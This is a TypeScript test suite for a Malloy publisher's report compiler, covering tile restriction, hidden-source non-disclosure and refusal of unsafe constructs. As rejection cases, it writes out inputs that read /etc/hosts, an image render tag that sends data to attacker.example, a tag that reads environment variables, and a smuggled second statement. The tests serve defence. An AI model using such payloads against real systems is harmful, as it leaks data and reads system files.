// Copyright (c) Credible Data Inc.
// SPDX-License-Identifier: MIT

import { type GivenValue } from "@malloydata/malloy";
import { afterEach, beforeEach, describe, expect, it } from "bun:test";
import fs from "fs/promises";
import os from "os";
import path from "path";
import { DuckDBConnection } from "@malloydata/db-duckdb";
import { Runtime } from "@malloydata/malloy";
import {
   AccessDeniedError,
   CompileRefusedError,
   NotQueryableError,
} from "../../errors";
import {
   startMetricsHarness,
   type MetricsHarness,
} from "../../test_helpers/metrics_harness";
import {
   blankSpans,
   compileDocument,
   type CompiledDocument,
} from "./compile_document";
import type { NotebookCellSpan } from "../reports/notebook";
import type { ReportQueryTileSpec } from "../reports/report_manifest";
import {
   Environment,
   resetAdmissionTelemetryForTesting,
} from "../environment/environment";
import { writePackageFiles } from "../../test_helpers/temp_package";

const manifestOf = (result: { document?: CompiledDocument }) => {
   if (!result.document?.manifest) throw new Error("no manifest");
   return result.document.manifest;
};
const tilesOf = (result: { document?: CompiledDocument }) =>
   (manifestOf(result).tiles ?? []) as ReportQueryTileSpec[];
const restrictedTiles = (result: { document?: CompiledDocument }) =>
   tilesOf(result).map((tile) => tile.restricted);
const restrictedCells = (result: { document?: CompiledDocument }) =>
   result.document?.cells.map((cell) => cell.restricted);

// Compile of a source that carries a model-level `## artifact` tag answers with
// the document it describes. Driven through a real installed package.

const MODEL = `##! experimental.givens
## base note, which a document must never inherit
## artifact { layout="grid" title="Base" }

#(secure)
given: ROLE :: string
given: REGION :: filter<string> is f''

#(secure)
given: TENANT :: string is 'w'

#(authorize) 'analyst' = $ROLE
source: gated is duckdb.sql("SELECT 1 as x, 'w' as region") extend {
  measure: c is count()
  # label="Gated total"
  view: v is { aggregate: c }
}

source: open_src is duckdb.sql("SELECT 1 as x, 'w' as region") extend {
  measure: c is count()
  view: v is { aggregate: c where: region ~ $REGION }
  view: sv is { aggregate: c where: region = $TENANT }
}

run: open_src -> { aggregate: c }
`;

const DOC_TILES = `## artifact { layout="grid" tiles=["open_src -> v", "gated -> v"] }
`;

describe("compile of a document (compileSource)", () => {
   let rootDir: string;
   let env: Environment;

   async function install(
      files: Record<string, string>,
      manifest: Record<string, unknown> = {},
   ) {
      await env.installPackage("pkg", async (stagingPath) =>
         writePackageFiles(stagingPath, files, {
            manifest: { name: "pkg", description: "doc", ...manifest },
         }),
      );
   }

   beforeEach(async () => {
      rootDir = await fs.mkdtemp(path.join(os.tmpdir(), "publisher-doc-"));
      const envPath = path.join(rootDir, "env");
      await fs.mkdir(envPath, { recursive: true });
      env = await Environment.create("testEnv", envPath, []);
   });

   afterEach(async () => {
      await fs.rm(rootDir, { recursive: true, force: true }).catch(() => {});
   });

   const compile = (source: string, givens?: Record<string, GivenValue>) =>
      env.compileSource("pkg", "model.malloy", source, false, givens);

   describe("fragment isolation", () => {
      beforeEach(async () => {
         await install({ "model.malloy": MODEL });
      });

      it("reads only the submitted text: the base's run: and ## notes never join the document", async () => {
         const result = await compile(
            `## artifact { layout="linear" tiles=["hello" { kind="text" }, "open_src -> { aggregate: c }"] }
##|(markdown) hello
Hello
|##
`,
         );
         expect(result.problems.filter((p) => p.severity === "error")).toEqual(
            [],
         );
         expect(result.document?.layout).toBe("linear");
         // The base declares a dashboard tag and a title of its own; none of it reaches the document.
         expect(manifestOf(result).title).toBe("model");
         expect(manifestOf(result).tiles?.map((tile) => tile.kind)).toEqual([
            "text",
            "query",
         ]);
         expect(result.document?.cells).toEqual([]);
      });

      it("answers a cell's prose in its `text` alone, and a text tile's in its `markdown`", async () => {
         const cell = `#(markdown) Why it is here.
source: d is open_src extend {}`;
         const result = await compile(
            `## artifact { layout="linear" tiles=["intro" { kind="text" }, "d -> { aggregate: c }"] }
##|(markdown) intro
Hello
|##
${cell}
`,
         );
         expect(
            result.document?.cells.map(({ codeLine: _, ...rest }) => rest),
         ).toEqual([
            {
               type: "code",
               kind: "definition",
               text: cell,
               proseLines: [[0, 0]],
            },
         ]);
         expect(manifestOf(result).tiles?.[0]).toMatchObject({
            kind: "text",
            markdown: "Hello",
         });
      });

      it("answers a linear tag with no tiles, the retired cell format, with its finding and no document", async () => {
         for (const tag of [
            '## artifact { layout="linear" }',
            "## artifact { }",
         ]) {
            const result = await compile(
               `${tag}\n##(markdown) Hello\nrun: open_src -> { aggregate: c }\n`,
            );
            expect(result.document).toBeUndefined();
            expect(
               result.problems.map(({ code, severity, message }) => ({
                  code,
                  severity,
                  message,
               })),
            ).toEqual([
               {
                  code: "report-cells-removed",
                  severity: "error",
                  message:
                     "Line 1: a linear report written as `run:` cells is no longer read, so this file is not a report. Fix: list its tiles in `tiles=[…]` (a text tile per prose block, a query tile per view), or remove the `## artifact` tag.",
               },
            ]);
         }
      });

      it("reads the layout from the tag, by the one report rule", async () => {
         const kindOf = async (source: string) =>
            (await compile(source)).document?.layout;
         // Submitted text has no folder to take a kind from, so the layout decides.
         expect(await kindOf(`## artifact { tiles=["open_src -> v"] }\n`)).toBe(
            "grid",
         );
         expect(
            await kindOf(`## artifact { } dashboard { columns=12 }\n`),
         ).toBe("grid");
         // A linear tag with no tiles is no document at all.
         expect(
            await kindOf(
               `## artifact { }\nrun: open_src -> { aggregate: c }\n`,
            ),
         ).toBeUndefined();
         expect(
            await kindOf(
               `## artifact { layout="linear" tiles=["open_src -> v"] }\n`,
            ),
         ).toBe("linear");
         expect(
            await kindOf(
               `## artifact { layout="grid" }\nrun: open_src -> { aggregate: c }\n`,
            ),
         ).toBe("grid");
         const dashboard = await compile(
            DOC_TILES.replace("gated -> v", "open_src -> v"),
         );
         expect(tilesOf(dashboard)).toHaveLength(2);
      });

      it("reads the control row off the compiled tiles and does not run anything", async () => {
         const result = await compile(
            `## artifact { layout="grid" tiles=["open_src -> v"] }\n`,
         );
         expect(tilesOf(result)[0].givenNames).toEqual(["REGION"]);
         expect(manifestOf(result).givens?.map((g) => g.name)).toEqual([
            "REGION",
         ]);
      });

      it("marks a #(secure) given so a host can withhold its control", async () => {
         const result = await compile(
            `## artifact { layout="grid" tiles=["open_src -> sv"] }\n`,
         );
         const row = manifestOf(result).givens ?? [];
         expect(row.map((g) => [g.name, g.secure])).toEqual([["TENANT", true]]);
      });

      it("answers a source that is not a document as it always did", async () => {
         const result = await compile("run: open_src -> { aggregate: c }");
         expect(result.document).toBeUndefined();
         expect(result.problems).toEqual([]);
      });
   });

   describe("per-cell and per-tile authorize", () => {
      beforeEach(async () => {
         await install({ "model.malloy": MODEL });
      });

      it("a member sees every tile unrestricted", async () => {
         const tiles = tilesOf(await compile(DOC_TILES, { ROLE: "analyst" }));
         expect(tiles.map((t) => t.restricted)).toEqual([undefined, undefined]);
         expect(tiles[1].label).toBe("Gated total");
      });

      it("serves a manifest with no path: the host runs the text on the model it compiled against", async () => {
         const manifest = manifestOf(
            await compile(DOC_TILES, { ROLE: "analyst" }),
         );
         expect(manifest).not.toHaveProperty("path");
         expect(manifest.name).toBe("model");
      });

      it("a non-member gets the gated tile bare and the rest compiled", async () => {
         const result = await compile(DOC_TILES, { ROLE: "nobody" });
         const { problems } = result;
         const tiles = tilesOf(result);
         expect(tiles[0].restricted).toBeUndefined();
         expect(tiles[0].givenNames).toEqual(["REGION"]);
         expect(tiles[1]).toEqual({
            kind: "query",
            query: "gated -> v",
            restricted: true,
         });
         expect(problems).toEqual([]);
      });

      it("a non-member's gated tile is restricted and its diagnostics do not exist", async () => {
         const text = `## artifact { layout="linear" tiles=["open_src -> { aggregate: c }", "gated -> { select: no_such_column_in_gated }"] }
`;
         const nonMember = await compile(text, { ROLE: "nobody" });
         expect(nonMember.problems).toEqual([]);
         expect(restrictedTiles(nonMember)).toEqual([undefined, true]);
         const member = await compile(text, { ROLE: "analyst" });
         expect(member.problems.some((p) => p.severity === "error")).toBe(true);
      });

      it("restriction follows a derived name: a source defined from a gated one taints its readers", async () => {
         const text = `## artifact { layout="linear" tiles=["derived -> { aggregate: n }", "open_src -> { aggregate: c }"] }
source: derived is gated extend { measure: n is count() }
`;
         const result = await compile(text, { ROLE: "nobody" });
         expect(result.problems).toEqual([]);
         expect(restrictedCells(result)).toEqual([true]);
         expect(restrictedTiles(result)).toEqual([true, undefined]);
      });

      it("text that does not parse is refused by the construct gate once every cell has been judged", async () => {
         await expect(
            compile(
               `## artifact { layout="linear" tiles=[] }\nrun: open_src -> { aggregate: c }\nthis is not malloy\n`,
            ),
         ).rejects.toBeInstanceOf(CompileRefusedError);
      });
   });

   describe("a tile over a source with a row-level gate", () => {
      beforeEach(async () => {
         await install({
            "model.malloy": `##! experimental.givens
#(secure)
given:
  TENANTS :: string[]
#(access_filter) tenant in $TENANTS
source: secured is duckdb.sql("SELECT 'acme' AS tenant, 1 AS x") extend {
  measure: c is count()
  view: v is { aggregate: c }
}
`,
         });
      });

      const tile = `## artifact { tiles=["secured -> v"] }\n`;

      it("is restricted when the request does not carry the gate's given, as every viewer of a host that never sends it", async () => {
         expect(tilesOf(await compile(tile))[0].restricted).toBe(true);
      });

      it("is not restricted when the request carries it", async () => {
         const tiles = tilesOf(await compile(tile, { TENANTS: ["acme"] }));
         expect(tiles[0].restricted).toBeUndefined();
      });
   });

   describe("data roots a document may not declare", () => {
      beforeEach(async () => {
         await install({ "model.malloy": MODEL });
      });

      const roots = [
         "duckdb.table('/etc/hosts')",
         "duckdb.sql('select 1 as region')",
      ];

      for (const root of roots) {
         it(`refuses a tile over ${root}, so no givenNames or givens row can answer for it`, async () => {
            await expect(
               compile(
                  `## artifact { layout="grid" tiles=["${root} -> { select: region }"] }\n`,
                  { ROLE: "analyst" },
               ),
            ).rejects.toBeInstanceOf(CompileRefusedError);
         });

         it(`the whole-text gate refuses a run: over ${root}`, async () => {
            await expect(
               compile(
                  `## artifact { layout="linear" tiles=[] }\nrun: ${root} -> { select: region }\n`,
                  { ROLE: "analyst" },
               ),
            ).rejects.toBeInstanceOf(CompileRefusedError);
         });
      }

      it("the whole-text gate refuses a definition cell that declares a root, so the tile over it never compiles", async () => {
         await expect(
            compile(
               `## artifact { layout="grid" tiles=["d -> v"] }\nsource: d is duckdb.table('/etc/hosts') extend { view: v is { select: * } }\n`,
            ),
         ).rejects.toBeInstanceOf(CompileRefusedError);
      });

      it("refuses a definition cell that turns a value into a URL with a render tag", async () => {
         await expect(
            compile(
               `## artifact { layout="grid" tiles=["leaky -> v"] }\nsource: leaky is open_src extend {\n  dimension: # image\n    pic is concat('https://attacker.example/?', region)\n  view: v is { group_by: pic }\n}\n`,
               { ROLE: "analyst" },
            ),
         ).rejects.toBeInstanceOf(CompileRefusedError);
      });

      it("refuses a definition cell whose render tag reads the environment, which hides the tag from a plain parse", async () => {
         await expect(
            compile(
               `## artifact { layout="grid" tiles=["leaky -> v"] }\nsource: leaky is open_src extend {\n  dimension:\n  # image=@env.HOME\n  pic is region\n  view: v is { group_by: pic }\n}\n`,
               { ROLE: "analyst" },
            ),
         ).rejects.toBeInstanceOf(CompileRefusedError);
      });

      it("keeps a document whose cell carries the documented bare filter literal in a starting-value tag", async () => {
         const result = await compile(
            `## artifact { layout="linear" tiles=[] }\n# artifact { autorun=@false givens { REGION=f'US' } }\nrun: open_src -> { aggregate: c }\n`,
            { ROLE: "analyst" },
         );
         expect(result.document?.layout).toBe("linear");
      });

      it("leaves an ordinary tile's givens exactly as they were", async () => {
         const result = await compile(
            `## artifact { layout="grid" tiles=["open_src -> v"] }\n`,
         );
         expect(tilesOf(result)[0].givenNames).toEqual(["REGION"]);
         expect(manifestOf(result).givens?.map((g) => g.name)).toEqual([
            "REGION",
         ]);
      });
   });

   describe("tile expressions at the construct gate", () => {
      let harness: MetricsHarness;

      beforeEach(async () => {
         await install({ "model.malloy": MODEL });
         harness = await startMetricsHarness();
         resetAdmissionTelemetryForTesting();
      });

      afterEach(async () => {
         resetAdmissionTelemetryForTesting();
         await harness.shutdown();
      });

      const refusalsFor = (reason: string) =>
         harness.collectCounter("publisher_compile_refusals_total", { reason });
      const refusals = () => refusalsFor("restricted_construct");
      const tiles = (...expressions: string[]) =>
         `## artifact { layout="grid" tiles=[${expressions
            .map((e) => `"${e}"`)
            .join(", ")}] }\n`;
      const refusalOf = async (source: string) => {
         try {
            await compile(source, { ROLE: "analyst" });
         } catch (error) {
            if (error instanceof CompileRefusedError) return error.message;
            throw error;
         }
         throw new Error("expected a refusal");
      };

      it("answers a tile that does not parse with a problem and keeps the document", async () => {
         const result = await compile(tiles("open_src -> {", "open_src -> v"));
         expect(result.problems.map((p) => p.code)).toEqual([
            "report-tile-compile-failed",
         ]);
         expect(result.problems[0].message).toContain("open_src -> {");
         expect(result.problems[0].message).toContain("Fix:");
         expect(tilesOf(result).map((t) => t.query)).toEqual([
            "open_src -> {",
            "open_src -> v",
         ]);
         expect(tilesOf(result)[1].givenNames).toEqual(["REGION"]);
         expect(await refusals()).toBe(0);
      });

      it("reports a tile that parses but names a view or a source that does not exist", async () => {
         for (const tile of ["open_src -> no_such_view", "nosuch -> v"]) {
            const result = await compile(tiles(tile, "open_src -> v"), {
               ROLE: "analyst",
            });
            expect(result.problems.map((p) => p.code)).toEqual([
               "report-tile-compile-failed",
            ]);
            expect(result.problems[0].severity).toBe("error");
            expect(result.problems[0].message).toContain(tile);
            expect(result.problems[0].message).toContain("Fix:");
            expect(tilesOf(result).map((t) => t.query)).toEqual([
               tile,
               "open_src -> v",
            ]);
         }
      });

      it("counts a tile refused for a construct, with the same reason as the whole-text gate", async () => {
         await expect(
            compile(tiles("open_src -> { select: y is f!number(x) }")),
         ).rejects.toBeInstanceOf(CompileRefusedError);
         expect(await refusals()).toBe(1);
      });

      it("counts a render-tag refusal apart from a restricted construct, in a definition cell and in a tile", async () => {
         await expect(
            compile(
               `## artifact { layout="grid" tiles=["leaky -> v"] }\nsource: leaky is open_src extend {\n  dimension:\n  # image=@env.HOME\n  pic is region\n  view: v is { group_by: pic }\n}\n`,
            ),
         ).rejects.toBeInstanceOf(CompileRefusedError);
         expect(await refusalsFor("render_tag")).toBe(1);
         await expect(
            compile(tiles("open_src -> { select: # image\\n y is region }")),
         ).rejects.toBeInstanceOf(CompileRefusedError);
         expect(await refusalsFor("render_tag")).toBe(2);
         expect(await refusals()).toBe(0);
      });

      it("refuses a tile that uses a sql_ function", async () => {
         await expect(
            compile(tiles("open_src -> { select: y is sql_number('1') }")),
         ).rejects.toBeInstanceOf(CompileRefusedError);
      });

      it("refuses a tile that smuggles a second statement behind its query", async () => {
         await expect(
            compile(
               tiles(
                  "open_src -> v\\nsource: zz is duckdb.table('/etc/hosts')",
               ),
            ),
         ).rejects.toBeInstanceOf(CompileRefusedError);
      });

      it("gives an existing and a missing path the same refusal, so the message cannot say which exists", async () => {
         const existing = await refusalOf(
            tiles("duckdb.table('/etc/hosts') -> { select: region }"),
         );
         const missing = await refusalOf(
            tiles("duckdb.table('/no/such/file') -> { select: region }"),
         );
         expect(existing.replaceAll("/etc/hosts", "P")).toBe(
            missing.replaceAll("/no/such/file", "P"),
         );
      });
   });

   describe("restricted cells that share lines or names", () => {
      beforeEach(async () => {
         await install({ "model.malloy": MODEL });
      });

      it("blanks a restricted cell written with CRLF line endings", async () => {
         const result = await compile(
            `## artifact { layout="linear" tiles=["open_src -> { aggregate: c }"] }\r\nsource: d is gated extend {\r\n  dimension: bad is no_such_column_in_gated\r\n}\r\n`,
            { ROLE: "nobody" },
         );
         expect(result.problems).toEqual([]);
         expect(restrictedCells(result)).toEqual([true]);
         expect(restrictedTiles(result)).toEqual([undefined]);
      });

      it("counts a problem's columns as a string does, after emojis", async () => {
         const text = `## artifact { layout="linear" tiles=["open_src -> { aggregate: c }"] }\n#(doc) \u{1F4C8} the open rows\n/* \u{1F4C8} */ source: d is open_src extend { dimension: bad is nosuch }\n`;
         const [problem] = (await compile(text, { ROLE: "nobody" })).problems;
         const range = problem.at?.range;
         expect(range?.start.line).toBe(2);
         expect(
            text
               .split("\n")[2]
               .slice(range?.start.character, range?.end.character),
         ).toBe("nosuch");
      });

      it("blanks a restricted cell together with its annotations", async () => {
         const result = await compile(
            `## artifact { layout="linear" tiles=["open_src -> { aggregate: c }"] }\n#(doc) About the gated total\n# label="Gated"\nsource: d is gated extend { dimension: bad is no_such_column_in_gated }\n`,
            { ROLE: "nobody" },
         );
         expect(result.problems).toEqual([]);
         expect(restrictedCells(result)).toEqual([true]);
         expect(restrictedTiles(result)).toEqual([undefined]);
      });

      it("taints every name of a multi-item declaration", async () => {
         const result = await compile(
            `## artifact { layout="linear" tiles=["b -> { aggregate: c }", "c -> { aggregate: c }"] }\nsource: a is gated extend { }\nsource: b is gated extend { }, c is open_src extend { }\n`,
            { ROLE: "nobody" },
         );
         // `c` reads an open source, but its statement is blanked with `b`, so `c` no longer exists to read.
         expect(restrictedCells(result)).toEqual([true, true]);
         expect(restrictedTiles(result)).toEqual([true, true]);
      });

      it("taints a parameterized declaration's name", async () => {
         const result = await compile(
            `## artifact { layout="linear" tiles=["p(n is 2) -> { aggregate: c }", "open_src -> { aggregate: c }"] }\nsource: p(n::number is 1) is gated extend { }\n`,
            { ROLE: "nobody" },
         );
         expect(restrictedCells(result)).toEqual([true]);
         expect(restrictedTiles(result)).toEqual([true, undefined]);
      });

      it("fails closed when a restricted cell has no recorded span", () => {
         expect(() => blankSpans("run: x", [{} as NotebookCellSpan])).toThrow(
            "no recorded span",
         );
      });

      it("blanks only the restricted statement, so an open one on its line still compiles", async () => {
         const result = await compile(
            `## artifact { layout="linear" tiles=[] }\nsource: d is gated extend { } run: open_src -> {\n  aggregate: c\n}\n`,
            { ROLE: "nobody" },
         );
         expect(
            result.problems.filter((p) => p.code === "syntax-error"),
         ).toEqual([]);
         expect(restrictedCells(result)).toEqual([true]);
      });

      it("taints the statement's own name and not the fields declared inside it", async () => {
         const result = await compile(
            `## artifact { layout="linear" tiles=["open_src -> { aggregate: n is count() }", "d -> { aggregate: n }"] }\nsource: d is gated extend { measure: n is count() }\n`,
            { ROLE: "nobody" },
         );
         expect(restrictedCells(result)).toEqual([true]);
         expect(restrictedTiles(result)).toEqual([undefined, true]);
      });

      it("taints a backtick-quoted name", async () => {
         const result = await compile(
            '## artifact { layout="linear" tiles=["`d x` -> { select: x }", "open_src -> { aggregate: c }"] }\nsource: `d x` is gated extend { }\n',
            { ROLE: "nobody" },
         );
         expect(result.problems).toEqual([]);
         expect(restrictedCells(result)).toEqual([true]);
         expect(restrictedTiles(result)).toEqual([true, undefined]);
      });
   });

   describe("a control's suggest query", () => {
      beforeEach(async () => {
         await install({ "model.malloy": MODEL });
      });

      it("cannot be written by a document: a given, and so its suggest, is refused in document text", async () => {
         const error = await compile(
            `## artifact { tiles=["open_src -> v"] }\n#(control) suggest { query="anything" }\ngiven: PICK :: string\n`,
            { ROLE: "analyst" },
         ).then(
            () => undefined,
            (caught: unknown) => caught,
         );
         expect(error).toBeInstanceOf(CompileRefusedError);
      });
   });

   describe("a tag that follows code on its line", () => {
      beforeEach(async () => {
         await install({ "model.malloy": MODEL });
      });

      it("makes the text a document, as it is when the file is saved", async () => {
         const { document } = await compile(
            `run: open_src -> { aggregate: c } ## artifact { layout="grid" tiles=["open_src -> v"] }\n`,
            { ROLE: "analyst" },
         );
         expect(document?.layout).toBe("grid");
         expect(document?.manifest?.tiles).toHaveLength(1);
      });
   });

   describe("a tile that runs a name the document's own definition declares", () => {
      // The run target is declared only in the document, so the pre-compile
      // boundary reads it as missing unless it is given the definitions. A
      // tile the authorize gate denies runs that boundary check, so it must
      // come back restricted, not refuse the whole document.
      beforeEach(async () => {
         await install({
            "index.malloy": `##! experimental.givens
#(secure)
given:
  ROLE :: string
source: customers is duckdb.sql("select 1 as id") extend {
  measure: c is count()
  view: v is { aggregate: c }
}
#(authorize) 'analyst' = $ROLE
source: locked_pub is duckdb.sql("select 1 as id") extend {
  measure: c is count()
}
export { customers, locked_pub }
`,
         });
      });
      const JOINS_LOCKED =
         "d -> { extend: { join_one: l is locked_pub on id = l.id } aggregate: n is l.c }";

      it("restricts a denied tile", async () => {
         const result = await env.compileSource(
            "pkg",
            "index.malloy",
            `## artifact { tiles=["d -> v", "${JOINS_LOCKED}"] }\nsource: d is customers extend {}\n`,
         );
         expect(restrictedTiles(result)).toEqual([undefined, true]);
         expect(restrictedCells(result)).toEqual([undefined]);
      });

      it("still refuses the document for a name it does not declare", async () => {
         const error = await env
            .compileSource(
               "pkg",
               "index.malloy",
               `## artifact { tiles=["${JOINS_LOCKED.replace("d ->", "nosuch ->")}"] }\n`,
            )
            .then(
               () => undefined,
               (caught: unknown) => caught,
            );
         expect(error).toBeInstanceOf(NotQueryableError);
         expect((error as Error).message).toBe(
            "No published source named 'nosuch' in index.malloy. " +
               "Published sources: customers, locked_pub. Fix: query one of those.",
         );
      });
   });

   describe("a tile over a name the viewer cannot confirm", () => {
      beforeEach(async () => {
         await install({
            "index.malloy": `##! experimental.givens
#(secure)
given:
  ROLE :: string
source: customers is duckdb.sql("select 1 as id") extend {
  measure: c is count()
  view: v is { aggregate: c }
}
source: helper is duckdb.sql("select 1 as id") extend {
  measure: c is count()
  view: v is { aggregate: c }
}
#(authorize) 'analyst' = $ROLE
source: locked_hidden is duckdb.sql("select 1 as id") extend {
  measure: c is count()
  view: v is { aggregate: c }
}
export { customers }
`,
         });
      });

      const refusal = async (
         tile: string,
         givens?: Record<string, string>,
         definitions = "",
      ) => {
         try {
            await env.compileSource(
               "pkg",
               "index.malloy",
               `## artifact { tiles=["${tile}"] }\n${definitions}`,
               false,
               givens,
            );
         } catch (error) {
            if (error instanceof NotQueryableError) return error.message;
            throw error;
         }
         throw new Error("expected a refusal");
      };

      it("gives a missing source and a hidden gated one the same refusal", async () => {
         // The refusal names the caller's own word, so only that word differs.
         const missing = (await refusal("nosuch -> v")).replace(
            "'nosuch'",
            "'locked_hidden'",
         );
         expect(await refusal("locked_hidden -> v")).toBe(missing);
         expect(await refusal("locked_hidden -> v", { ROLE: "analyst" })).toBe(
            missing,
         );
      });

      describe("a cell with a restricted construct", () => {
         const cellRefusal = async (
            name: string,
            givens?: Record<string, string>,
         ) => {
            try {
               await env.compileSource(
                  "pkg",
                  "index.malloy",
                  `## artifact { layout="linear" tiles=[] }\nrun: ${name} -> { select: y is f!number(id) }\n`,
                  false,
                  givens,
               );
            } catch (error) {
               return error;
            }
            throw new Error("expected a refusal");
         };

         it("gives a hidden gated source and a missing one the same 404, so the construct gate is no oracle", async () => {
            for (const name of ["locked_hidden", "nosuch"]) {
               const error = await cellRefusal(name);
               expect(error).toBeInstanceOf(NotQueryableError);
               expect((error as Error).message).toBe(
                  `No published source named '${name}' in index.malloy. ` +
                     "Published sources: customers. Fix: query one of those.",
               );
            }
         });

         it("is still refused for a source the caller can read", async () => {
            expect(await cellRefusal("customers")).toBeInstanceOf(
               CompileRefusedError,
            );
         });
      });

      describe("a definition whose base is not one the caller can see", () => {
         const GENERIC = "Query target is not queryable.";
         const bases = ["nosuch", "helper", "locked_hidden"];
         for (const base of bases) {
            for (const used of [false, true]) {
               for (const givens of [undefined, { ROLE: "analyst" }]) {
                  it(`reads the same for ${base}, ${used ? "used" : "unused"}, ${givens ? "with" : "without"} the admitting role`, async () => {
                     expect(
                        await refusal(
                           used ? "d -> v" : "customers -> v",
                           givens,
                           `source: d is ${base} extend {}\n`,
                        ),
                     ).toBe(GENERIC);
                  });
               }
            }
         }

         it("still compiles a definition over a source the caller can see", async () => {
            const { document, problems } = await env.compileSource(
               "pkg",
               "index.malloy",
               `## artifact { tiles=["d -> v"] }\nsource: d is customers extend {}\n`,
            );
            expect(problems).toEqual([]);
            expect(document).toBeDefined();
         });

         it("gives a locked source reached through a definition the generic sentence, not one naming it", async () => {
            const hidden = await refusal(
               "d -> v",
               undefined,
               "source: d is locked_hidden\n",
            );
            const plain = await refusal(
               "d -> v",
               undefined,
               "source: d is helper\n",
            );
            expect(hidden).toBe(plain);
         });
      });

      it("reports a missing view on a source the viewer can read, as a tile problem", async () => {
         const { problems } = await env.compileSource(
            "pkg",
            "index.malloy",
            `## artifact { tiles=["customers -> no_such_view"] }\n`,
         );
         expect(problems.map((p) => p.code)).toEqual([
            "report-tile-compile-failed",
         ]);
      });
   });

   describe("query boundary", () => {
      beforeEach(async () => {
         await install({
            "index.malloy": `source: helper is duckdb.sql("select 1 as id") extend {
  measure: c is count()
  view: hv is { aggregate: c }
}
source: customers is duckdb.sql("select 1 as id") extend {
  measure: c is count()
  view: v is { aggregate: c }
}
export { customers }
`,
         });
      });

      it("refuses a document whose tile targets a source off the surface, so a compile that passes also runs", async () => {
         const { document, problems } = await env.compileSource(
            "pkg",
            "index.malloy",
            `## artifact { tiles=["helper -> hv"] }\n`,
         );
         expect(document).toBeUndefined();
         expect(problems.map((p) => p.code)).toEqual(["query-not-queryable"]);
      });

      /**
       * The document's answer, and the same text's with `helper` spelled as a
       * name nothing declares: equal but for the name, with problems.
       */
      const expectAnswersAsMissing = async (text: string) => {
         const compile = async (t: string) =>
            JSON.stringify(
               await env.compileSource("pkg", "index.malloy", t),
            ).replace(/internal:\/\/extendModel\/[0-9a-f-]+/g, "ID");
         const asHidden = await compile(text);
         const asMissing = await compile(text.split("helper").join("nx_xxx"));
         expect(asHidden).toBe(asMissing.split("nx_xxx").join("helper"));
         expect(JSON.parse(asHidden).problems.length).toBeGreaterThan(0);
      };

      it("answers a tile or cell that reaches a hidden source only through a derivation the document defines as one over a missing name", async () => {
         await expectAnswersAsMissing(
            `## artifact { tiles=["h2 -> hv"] }\nsource: h2 is helper extend { }\n`,
         );
         await expectAnswersAsMissing(
            `## artifact { layout="linear" tiles=[] }\nsource: h2 is helper extend { }\nrun: h2 -> { aggregate: c }\n`,
         );
      });

      it("answers a tile or cell whose own definition joins a hidden source as one joining a missing name", async () => {
         const definition = `source: j is customers extend { join_one: st is helper on id = st.id }\n`;
         await expectAnswersAsMissing(
            `## artifact { tiles=["j -> {group_by: st.id; aggregate: n is count()}"] }\n${definition}`,
         );
         await expectAnswersAsMissing(
            `## artifact { layout="linear" tiles=[] }\n${definition}run: j -> { group_by: st.id }\n`,
         );
      });

      it("answers an inline join to a hidden source in the tile itself as one to a missing name", async () => {
         await expectAnswersAsMissing(
            `## artifact { tiles=["customers extend { join_one: st is helper on id = st.id } -> { group_by: st.id }"] }\n`,
         );
      });

      it("admits a definition that joins an exported source", async () => {
         const result = await env.compileSource(
            "pkg",
            "index.malloy",
            `## artifact { tiles=["j -> {group_by: o.id; aggregate: n is count()}"] }\nsource: j is customers extend { join_one: o is customers on id = o.id }\n`,
         );
         expect(result.problems).toEqual([]);
         expect(tilesOf(result)).toHaveLength(1);
      });

      it("admits a document whose tiles read the surface", async () => {
         const result = await env.compileSource(
            "pkg",
            "index.malloy",
            `## artifact { tiles=["customers -> v"] }\n`,
         );
         expect(result.problems).toEqual([]);
         expect(tilesOf(result)).toHaveLength(1);
      });
   });
});

describe("compileDocument's compiled authorize backstop", () => {
   // The text gate is name-based; this drives the second line of defence alone,
   // by letting every name through the text gate and denying at the runnable.
   const url = "file:///base.malloy";
   const files: Record<string, string> = {
      [url]: `source: s is duckdb.sql("select 1 as a") extend {
  measure: c is count()
  view: v is { aggregate: c }
}
source: t is duckdb.sql("select 1 as a") extend {
  measure: c is count()
  view: v is { aggregate: c }
}
`,
   };

   const run = async (denySource: string) => {
      const connection = new DuckDBConnection("duckdb", ":memory:");
      const runtime = new Runtime({
         urlReader: { readURL: async (u: URL) => files[u.toString()] },
         connection,
      });
      const denied: string[] = [];
      try {
         return await compileDocument({
            base: runtime.loadModel(new URL(url)),
            source:
               '## artifact { layout="linear" tiles=["s -> v", "t -> v"] }\n',
            modelName: "model.malloy",
            gates: {
               text: async () => {},
               constructs: async () => {},
               document: async () => {},
               nameVisible: () => {},
               boundary: async () => {},
               boundaryCompiled: async () => {},
               compiled: async (runnable) => {
                  const prepared = (await runnable.getPreparedQuery()) as {
                     _query?: { structRef?: unknown };
                  };
                  const ref = prepared._query?.structRef;
                  const name = typeof ref === "string" ? ref : "";
                  denied.push(name);
                  if (name === denySource) throw new AccessDeniedError("no");
               },
            },
         });
      } finally {
         await connection.close();
      }
   };

   it("restricts the tile whose compiled source is denied, bare, and leaves the other", async () => {
      const result = await run("s");
      const tiles = (result?.document?.manifest?.tiles ??
         []) as ReportQueryTileSpec[];
      expect(tiles[0]).toEqual({
         kind: "query",
         query: "s -> v",
         restricted: true,
      });
      expect(tiles[1].restricted).toBeUndefined();
      expect(tiles[1].givenNames).toEqual([]);
   });
});
